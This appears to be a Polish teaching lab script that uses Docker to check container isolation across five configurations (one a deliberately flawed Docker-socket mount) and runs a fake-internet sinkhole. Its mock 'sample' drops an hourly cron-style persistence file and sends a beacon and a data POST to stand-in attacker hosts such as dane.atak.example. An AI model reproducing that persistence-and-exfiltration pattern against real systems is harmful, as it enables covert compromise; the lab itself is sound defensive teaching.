"""Lab 32/01: sprawdź izolację, ZANIM uruchomisz próbkę — cztery konfiguracje kontenera i fałszywy internet.

Uruchomienie:  python -I ns32_01_safelab_lab.py [--json]     (Docker; obraz python:3.13-alpine usuwany na końcu, jeśli go nie było)
„Próbka” tylko zapisuje jeden plik i wysyła słowo TEST. Kontener współdzieli jądro z maszyną Dockera:
ten lab uczy sprawdzania izolacji i nie jest miejscem dla prawdziwego malware.
"""
import http.server, json, subprocess, sys, threading, time
from concurrent.futures import ThreadPoolExecutor

sys.stdout.reconfigure(encoding='utf-8')
OBRAZ, P = 'python:3.13-alpine', 'ns3201-'

# Test izolacji: każda próba ma krótki limit czasu. Niczego nie wysyła poza otwarciem połączenia.
TEST = r'''
import json, os, socket, sys
socket.setdefaulttimeout(3)
def tcp(h, p):
    try:
        socket.create_connection((h, p), 3).close()
        return True
    except OSError:
        return False
def dns(n):
    try:
        return socket.gethostbyname(n)
    except OSError:
        return None
def zapis(p):
    try:
        open(p, "w").write("TEST"); return True
    except OSError:
        return False
caps = int(next(l.split()[1] for l in open("/proc/self/status") if l.startswith("CapEff")), 16)
print(json.dumps({"dns": dns("example.com"), "internet": tcp("1.1.1.1", 443), "host": tcp("host.docker.internal", int(sys.argv[1])),
  "sasiad": tcp("sasiad", 8080), "gniazdo": os.path.exists("/var/run/docker.sock"), "root": os.getuid() == 0, "uprawnienia": bin(caps).count("1"), "zapis": zapis("/etc/probka")}))
'''
# Fałszywy internet: DNS odpowiada zawsze własnym adresem, HTTP zapisuje żądania i zwraca 200.
SIEC = r'''
import http.server, socket, socketserver, struct, threading
ja = socket.gethostbyname(socket.gethostname())
class D(socketserver.BaseRequestHandler):
    def handle(self):
        q, s = self.request
        n, i = [], 12
        while q[i]:
            n.append(q[i+1:i+1+q[i]].decode()); i += q[i] + 1
        typ = struct.unpack(">H", q[i+1:i+3])[0]
        odp = q[12:i+5]
        a = b"\xc0\x0c\x00\x01\x00\x01\x00\x00\x00\x3c\x00\x04" + socket.inet_aton(ja) if typ == 1 else b""
        s.sendto(q[:2] + b"\x81\x80\x00\x01" + struct.pack(">H", bool(a)) + b"\0\0\0\0" + odp + a, self.client_address)
        if typ == 1: print("DNS", ".".join(n), flush=True)
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self): self.obsluz()
    def do_POST(self): self.obsluz()
    def obsluz(self):
        t = self.rfile.read(int(self.headers.get("Content-Length") or 0)).decode()
        print("HTTP", self.command, self.headers["Host"], self.path, t or "-", flush=True)
        self.send_response(200); self.end_headers(); self.wfile.write(b"OK")
    def log_message(self, *a): pass
threading.Thread(target=socketserver.ThreadingUDPServer(("0.0.0.0", 53), D).serve_forever, daemon=True).start()
print("GOTOWE", ja, flush=True)
http.server.ThreadingHTTPServer(("0.0.0.0", 80), H).serve_forever()
'''
PROBKA = r'''
import urllib.request
open("/tmp/.ukryty", "w").write("TEST")
with open("/etc/periodic/hourly/aktualizacja", "w") as f: f.write("#!/bin/sh\n# TEST\n")
urllib.request.urlopen("http://aktualizacje.atak.example/rejestracja?id=LAB").read()
urllib.request.urlopen("http://dane.atak.example/wyslij", data=b"TEST").read()
'''


def d(*a, ok=True, t=300):
    r = subprocess.run(['docker', *a], capture_output=True, timeout=t)
    if ok and r.returncode:
        raise RuntimeError(' '.join(a)[:150] + '\n' + r.stderr.decode('utf-8', 'replace')[-800:])
    return r.stdout.decode('utf-8', 'replace').strip()


def sprzataj():
    ids = d('ps', '-aq', '--filter', 'label=lab=ns3201', ok=False).split()
    if ids:
        d('rm', '-f', '-v', *ids, ok=False)
    for n in ('zwykla', 'wew'):
        d('network', 'rm', P + n, ok=False)


class Cichy(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass


def main():
    byl = bool(d('images', '-q', OBRAZ))
    sprzataj()
    host = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Cichy)        # usługa dostępna tylko lokalnie na hoście
    threading.Thread(target=host.serve_forever, daemon=True).start()
    port = str(host.server_port)
    W = {'konfiguracje': []}
    L = ['--label', 'lab=ns3201', '--memory', '256m']
    try:
        if not byl:
            d('pull', '-q', OBRAZ)
        d('network', 'create', P + 'zwykla')
        d('network', 'create', '--internal', P + 'wew')
        for s in ('zwykla', 'wew'):
            d('run', '-d', *L, '--name', P + 'sasiad-' + s, '--network', P + s, '--network-alias', 'sasiad', OBRAZ, 'python', '-m', 'http.server', '8080')
        time.sleep(1.5)
        TW = ['--cap-drop', 'ALL', '--security-opt', 'no-new-privileges', '--read-only', '--user', '65534:65534', '--pids-limit', '64']
        KONF = (('A domyślna sieć', ['--network', P + 'zwykla']), ('B sieć --internal', ['--network', P + 'wew']), ('C --network none', ['--network', 'none']),
                           ('D none + zaostrzenia', ['--network', 'none', *TW]), ('E błąd: gniazdo Dockera', ['--network', 'none', '-v', '/var/run/docker.sock:/var/run/docker.sock']))
        with ThreadPoolExecutor(5) as w:
            W['konfiguracje'] = list(w.map(lambda k: [k[0], json.loads(d('run', '--rm', *L, *k[1], OBRAZ, 'python', '-c', TEST, port))], KONF))
        # fałszywy internet w sieci bez wyjścia
        d('run', '-d', *L, '--name', P + 'siec', '--network', P + 'wew', OBRAZ, 'python', '-u', '-c', SIEC)
        for _ in range(40):
            o = d('logs', P + 'siec')
            if 'GOTOWE' in o:
                break
            time.sleep(.25)
        ip = o.split('GOTOWE ')[1].split()[0]
        d('run', *L, '--name', P + 'probka', '--network', P + 'wew', '--dns', ip, OBRAZ, 'python', '-c', PROBKA)
        W['fałszywy_internet'] = [x for x in d('logs', P + 'siec').splitlines() if not x.startswith('GOTOWE')]
        zm = [x for x in d('diff', P + 'probka').splitlines() if x.startswith('A')]
        W['zmiany'], W['zmiany_szum'] = [x for x in zm if not x.endswith(('.pyc', '__pycache__'))], sum(x.endswith(('.pyc', '__pycache__')) for x in zm)
        # „migawka”: nowy kontener z tego samego obrazu
        d('rm', '-f', '-v', P + 'probka')
        W['po_odtworzeniu'] = d('run', '--rm', *L, '--network', 'none', OBRAZ, 'sh', '-c', 'ls /tmp/.ukryty /etc/periodic/hourly/aktualizacja 2>/dev/null | wc -l')
        # wspólne jądro
        W['jadro'] = len({d('run', '--rm', *L, '--network', 'none', OBRAZ, 'uname', '-r'), d('info', '--format', '{{.KernelVersion}}')})
    finally:
        sprzataj()
        host.shutdown()
        if not byl:
            d('rmi', OBRAZ, ok=False)
    print(json.dumps(W, ensure_ascii=False, indent=None if '--json' in sys.argv else 1))


if __name__ == '__main__':
    main()
